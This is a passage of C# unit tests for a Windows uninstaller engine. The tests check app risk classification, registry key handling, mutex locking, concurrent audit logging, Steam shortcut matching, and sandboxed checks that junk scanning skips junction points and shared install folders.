            "Microsoft.WindowsStore_22409.1401.0.0_x64__8wekyb3d8bbwe",
            "Microsoft.DesktopAppInstaller_1.24.0.0_x64__8wekyb3d8bbwe",
            "Microsoft.VCLibs.140.00_14.0.33519.0_x64__8wekyb3d8bbwe",
            "Microsoft.UI.Xaml.2.8_8.2310.30001.0_x64__8wekyb3d8bbwe",
            "Microsoft.SecHealthUI_1000.25873.0.0_x64__8wekyb3d8bbwe",
            "Microsoft.Windows.ShellExperienceHost_10.0.22621.1_neutral_neutral_cw5n1h2txyewy"
        })
        {
            var (lvl, _) = BcuEngineService.ClassifyAppRisk(new ApplicationUninstallerEntry
            {
                DisplayName = pkg.Split('_')[0],
                UninstallerKind = UninstallerType.StoreApp,
                RatingId = pkg.Split('_')[0],
                Comment = pkg
            });
            Assert.Equal("critical", lvl);
        }

        var (oculusLvl, _) = BcuEngineService.ClassifyAppRisk(new ApplicationUninstallerEntry
        {
            DisplayName = "Beat Saber",
            UninstallerKind = UninstallerType.Oculus
        });
        Assert.Equal("caution", oculusLvl);
    }

    [Fact]
    public void RegBackup_DetectsAmbiguousHkcrMergedKeys()
    {
        // 非 HKCR 路径永远不误判为歧义合并键
        Assert.False(RegBackupService.IsAmbiguousHkcrMergedKey(_environment.RegistryRoot + @"\demo"));
        Assert.False(RegBackupService.IsAmbiguousHkcrMergedKey(@"HKEY_LOCAL_MACHINE\SOFTWARE\Classes\.txt"));

        // 仅存在于单侧 HKCU\Software\Classes 的测试键不应误判为歧义
        var uniqueProg = _environment.ReserveProgId();
        var cuKey = $@"HKEY_CURRENT_USER\SOFTWARE\Classes\{uniqueProg}";
        using (var k = RegBackupService.CreateKey(cuKey)!)
            k.SetValue("", "ok");
        Assert.False(RegBackupService.IsAmbiguousHkcrMergedKey($@"HKEY_CLASSES_ROOT\{uniqueProg}"));
    }

    [Fact]
    public void CrossProcessMutationGuard_EnforcesExclusiveOwnershipAcrossThreadsAndRecovers()
    {
        var mutexName = @"Local\OpenUninstall.TestMutex." + Guid.NewGuid().ToString("N");
        var acquiredSignal = new ManualResetEventSlim(false);
        var releaseSignal = new ManualResetEventSlim(false);

        Exception? threadErr = null;
        var holder = new Thread(() =>
        {
            try
            {
                using var g = BcuEngineService.CrossProcessMutationGuard.TryAcquire(0, mutexName);
                Assert.NotNull(g);
                acquiredSignal.Set();
                releaseSignal.Wait(TimeSpan.FromSeconds(10));
            }
            catch (Exception ex)
            {
                threadErr = ex;
                acquiredSignal.Set();
            }
        });
        holder.Start();
        Assert.True(acquiredSignal.Wait(TimeSpan.FromSeconds(5)));
        Assert.Null(threadErr);

        // 另一线程持有锁时必须非阻塞立即拒绝
        using (var contending = BcuEngineService.CrossProcessMutationGuard.TryAcquire(0, mutexName))
        {
            Assert.Null(contending);
        }

        releaseSignal.Set();
        holder.Join(TimeSpan.FromSeconds(5));
        Assert.Null(threadErr);

        // 释放后立即可重新获取
        using var afterRelease = BcuEngineService.CrossProcessMutationGuard.TryAcquire(0, mutexName);
        Assert.NotNull(afterRelease);
    }

    [Fact]
    public async Task AuditLogService_AppendsValidStructuredJsonlAndCrashLogsConcurrently()
    {
        var origLogsEnv = Environment.GetEnvironmentVariable("OU_LOGS_ROOT");
        var testLogs = Path.Combine(SafetyGate.SandboxDir, "audit_test_" + Guid.NewGuid().ToString("N")[..8]);
        Environment.SetEnvironmentVariable("OU_LOGS_ROOT", testLogs);
        try
        {
            var tasks = Enumerable.Range(0, 8).Select(i => Task.Run(() =>
            {
                AuditLogService.WriteAudit("testAction", new { idx = i, label = $"并发测试-{i}" });
            })).ToArray();
            await Task.WhenAll(tasks);

            AuditLogService.WriteCrash("UnitTestCrash", new InvalidOperationException("simulated crash"));

            Assert.True(File.Exists(AuditLogService.AuditFilePath));
            Assert.True(File.Exists(AuditLogService.CrashFilePath));

            var lines = AuditLogService.ReadRecentAuditLines(20);
            Assert.Equal(8, lines.Count);
            foreach (var line in lines)
            {
                using var doc = System.Text.Json.JsonDocument.Parse(line);
                Assert.Equal("testAction", doc.RootElement.GetProperty("action").GetString());
                Assert.True(doc.RootElement.GetProperty("pid").GetInt32() > 0);
            }

            var crashContent = File.ReadAllText(AuditLogService.CrashFilePath);
            Assert.Contains("UnitTestCrash", crashContent);
            Assert.Contains("simulated crash", crashContent);
        }
        finally
        {
            Environment.SetEnvironmentVariable("OU_LOGS_ROOT", origLogsEnv);
            RollbackTrashService.RemoveDirectorySafe(testLogs);
        }
    }

    [Fact]
    public void BcuScanners_ShortcutSteamAppIdBoundaryAndCommonDriveSkipsReparsePoints()
    {
        // 1. ShortcutJunk 必须按精确数字词边界匹配 Steam AppID，禁止 "73" 误匹配 "730" 或 "1730"
        Assert.True(UninstallTools.Junk.Finders.Misc.ShortcutJunk.MatchesSteamAppId(
            "steam://rungameid/73", "73"));
        Assert.True(UninstallTools.Junk.Finders.Misc.ShortcutJunk.MatchesSteamAppId(
            "\"C:\\Program Files (x86)\\Steam\\steam.exe\" -applaunch 73 -novid", "73"));
        Assert.False(UninstallTools.Junk.Finders.Misc.ShortcutJunk.MatchesSteamAppId(
            "steam://rungameid/730", "73"));
        Assert.False(UninstallTools.Junk.Finders.Misc.ShortcutJunk.MatchesSteamAppId(
            "steam://rungameid/173", "73"));
        Assert.False(UninstallTools.Junk.Finders.Misc.ShortcutJunk.MatchesSteamAppId(
            "C:\\Tools\\app73\\run.exe", "73"));

        // 2. CommonDriveJunkScanner 递归遍历时必须跳过 NTFS 联接点（ReparsePoint），不得穿透到外部受害目录
        var root = Path.Combine(SafetyGate.SandboxDir, "bcu_reparse_scan_" + Guid.NewGuid().ToString("N")[..8]);
        var scanBase = Path.Combine(root, "ScanBase");
        var victimOutside = Path.Combine(root, "VictimOutside");
        var realAppDir = Path.Combine(scanBase, "RedTeamPhantomApp");
        var juncDir = Path.Combine(scanBase, "RedTeamPhantomAppLink");
        var victimNested = Path.Combine(victimOutside, "RedTeamPhantomApp");
        Directory.CreateDirectory(realAppDir);
        Directory.CreateDirectory(victimNested);
        try
        {
            var psi = JunctionCommand(juncDir, victimOutside);
            using (var p = System.Diagnostics.Process.Start(psi)!)
            {
                p.WaitForExit(5000);
                Assert.Equal(0, p.ExitCode);
            }

            var target = new ApplicationUninstallerEntry
            {
                DisplayName = "RedTeamPhantomApp",
                Publisher = "RedTeamLab",
                InstallLocation = realAppDir
            };
            var scanner = new UninstallTools.Junk.Finders.Drive.CommonDriveJunkScanner();
            var allProp = typeof(UninstallTools.Junk.Finders.JunkCreatorBase)
                .GetProperty("AllUninstallers", System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.NonPublic);
            Assert.NotNull(allProp);
            allProp!.SetValue(scanner, new List<ApplicationUninstallerEntry> { target });

            var findMethod = typeof(UninstallTools.Junk.Finders.Drive.CommonDriveJunkScanner)
                .GetMethod("FindJunkRecursively", System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.NonPublic);
            Assert.NotNull(findMethod);

            var found = ((IEnumerable<UninstallTools.Junk.Containers.FileSystemJunk>)findMethod!.Invoke(
                scanner,
                new object[] { new DirectoryInfo(scanBase), target, 0 })!).ToList();

            Assert.Contains(found, j => string.Equals(
                SafetyGate.CanonicalizePath(j.Path.FullName),
                SafetyGate.CanonicalizePath(realAppDir),
                StringComparison.OrdinalIgnoreCase));
            Assert.DoesNotContain(found, j =>
                SafetyGate.CanonicalizePath(j.Path.FullName).Contains("RedTeamPhantomAppLink", StringComparison.OrdinalIgnoreCase) ||
                SafetyGate.CanonicalizePath(j.Path.FullName).Contains("VictimOutside", StringComparison.OrdinalIgnoreCase));
        }
        finally
        {
            UnlinkJunctions(juncDir);
            RollbackTrashService.RemoveDirectorySafe(root);
        }
    }

    [Fact]
    public void BcuEngine_IsSharedOrAncestorOfInstalledApp_DetectsParentAndSameRootWithoutFalseSiblingHit()
    {
        var liveRoots = new List<(string RootPath, string AppName)>
        {
            (SafetyGate.CanonicalizePath(@"D:\Suite\AppA"), "App A"),
            (SafetyGate.CanonicalizePath(@"C:\Program Files\Python312"), "Python 3.12")
        };

        // 命中共享父目录与同目录
        Assert.True(BcuEngineService.IsSharedOrAncestorOfInstalledApp(
            SafetyGate.CanonicalizePath(@"D:\Suite"), liveRoots, out var conflict1));
        Assert.Equal("App A", conflict1);

        Assert.True(BcuEngineService.IsSharedOrAncestorOfInstalledApp(
            SafetyGate.CanonicalizePath(@"C:\Program Files\Python312"), liveRoots, out var conflict2));
        Assert.Equal("Python 3.12", conflict2);

        // 不应误伤前缀相似的兄弟目录
        Assert.False(BcuEngineService.IsSharedOrAncestorOfInstalledApp(
            SafetyGate.CanonicalizePath(@"D:\Suite\AppA2"), liveRoots, out _));
        Assert.False(BcuEngineService.IsSharedOrAncestorOfInstalledApp(
            SafetyGate.CanonicalizePath(@"C:\Program Files\Python312_Old"), liveRoots, out _));
    }
}
